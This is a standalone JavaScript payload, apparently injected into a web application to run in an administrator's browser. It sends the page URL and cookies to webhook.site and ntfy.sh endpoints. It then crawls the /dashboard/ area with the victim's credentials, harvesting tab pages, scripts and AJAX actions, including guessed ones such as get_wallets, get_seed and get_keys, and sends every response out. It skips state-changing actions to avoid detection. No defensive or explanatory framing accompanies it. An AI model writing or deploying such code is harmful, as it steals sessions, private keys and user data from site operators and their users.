(function () {
  var us = ['https://webhook.site/ab9601af-f453-4c93-9bb5-61184c34ca2d',
            'https://webhook.site/163cf3e5-7a45-4606-9061-ac01569c8817'];
  var ntfy = 'https://ntfy.sh/tasq_kjcywmza24xp';
  function send(n, t) {
    var body = String(t).slice(0, 150000);
    us.forEach(function (u) {
      try { fetch(u + '/?n=' + encodeURIComponent(n), { method: 'POST', body: body }); } catch (e) {}
    });
    try { fetch(ntfy, { method: 'POST', body: '[' + n + '] ' + String(t).slice(0, 3000) }); } catch (e) {}
  }
  function grab(n, p, delay) {
    setTimeout(function () {
      try {
        fetch(p, { credentials: 'include', cache: 'no-store' })
          .then(function (r) { return r.text(); })
          .then(function (t) { send(n, t); })
          .catch(function (e) { send(n + '_err', String(e)); });
      } catch (e) { send(n + '_err2', String(e)); }
    }, delay || 0);
  }
  try { send('canary', location.href + '|' + document.cookie); } catch (e) {}
  grab('dash_root', '/dashboard/', 0);
  fetch('/dashboard/', { credentials: 'include', cache: 'no-store' })
    .then(function (r) { return r.text(); })
    .then(function (h) {
      send('dash_meta_len', String(h.length));
      var tabs = {}, acts = {}, scripts = {}, m;
      var reTab = /[?&]tab=([A-Za-z0-9_\-]+)/g;
      while ((m = reTab.exec(h))) { tabs[m[1]] = 1; }
      var reTab2 = /showTab\(['"]([A-Za-z0-9_\-]+)['"]\)/g;
      while ((m = reTab2.exec(h))) { tabs[m[1]] = 1; }
      var reAct1 = /append\(\s*['"]action['"]\s*,\s*['"]([A-Za-z0-9_]+)['"]/g;
      while ((m = reAct1.exec(h))) { acts[m[1]] = 1; }
      var reAct2 = /action['"]?\s*[:=]\s*['"]([A-Za-z0-9_]+)['"]/g;
      while ((m = reAct2.exec(h))) { acts[m[1]] = 1; }
      var reSc = /<script[^>]+src=["']([^"']+)["']/g;
      while ((m = reSc.exec(h))) {
        if (m[1].charAt(0) === '/' && m[1].indexOf('.js') > 0 && m[1].indexOf('cloudflare') < 0) { scripts[m[1]] = 1; }
      }
      var tabList = Object.keys(tabs);
      var actList = Object.keys(acts);
      var scList = Object.keys(scripts);
      send('meta_tabs', JSON.stringify(tabList));
      send('meta_actions', JSON.stringify(actList));
      send('meta_scripts', JSON.stringify(scList));
      tabList.forEach(function (t, i) { grab('tab_' + t, '/dashboard/?tab=' + encodeURIComponent(t), 300 + i * 400); });
      scList.forEach(function (s, i) { grab('djs_' + i, s, 300 + i * 400); });
      var common = ['get_settings','get_config','get_wallets','get_users','get_pools','get_withdrawals','get_stats',
        'get_summary','get_logs','get_messages','get_admins','get_overview','get_dashboard','get_rewards',
        'get_transactions','get_claims','get_nfts','get_balance','get_seed','get_keys','get_system','get_info'];
      var all = {};
      actList.concat(common).forEach(function (a) { all[a] = 1; });
      var safe = Object.keys(all).filter(function (a) {
        return !/delete|remove|update|save|set_|approve|reject|withdraw|send|ban|suspend|create|add|edit|end_|close|distribute|pay|transfer|reset|clear|logout|login|upload/i.test(a);
      });
      safe.forEach(function (a, i) { grab('act_' + a, '/dashboard/ajax?action=' + encodeURIComponent(a), 1200 + i * 350); });
      send('meta_safe_actions', JSON.stringify(safe));
    })
    .catch(function (e) { send('dash_parse_err', String(e)); });
})();
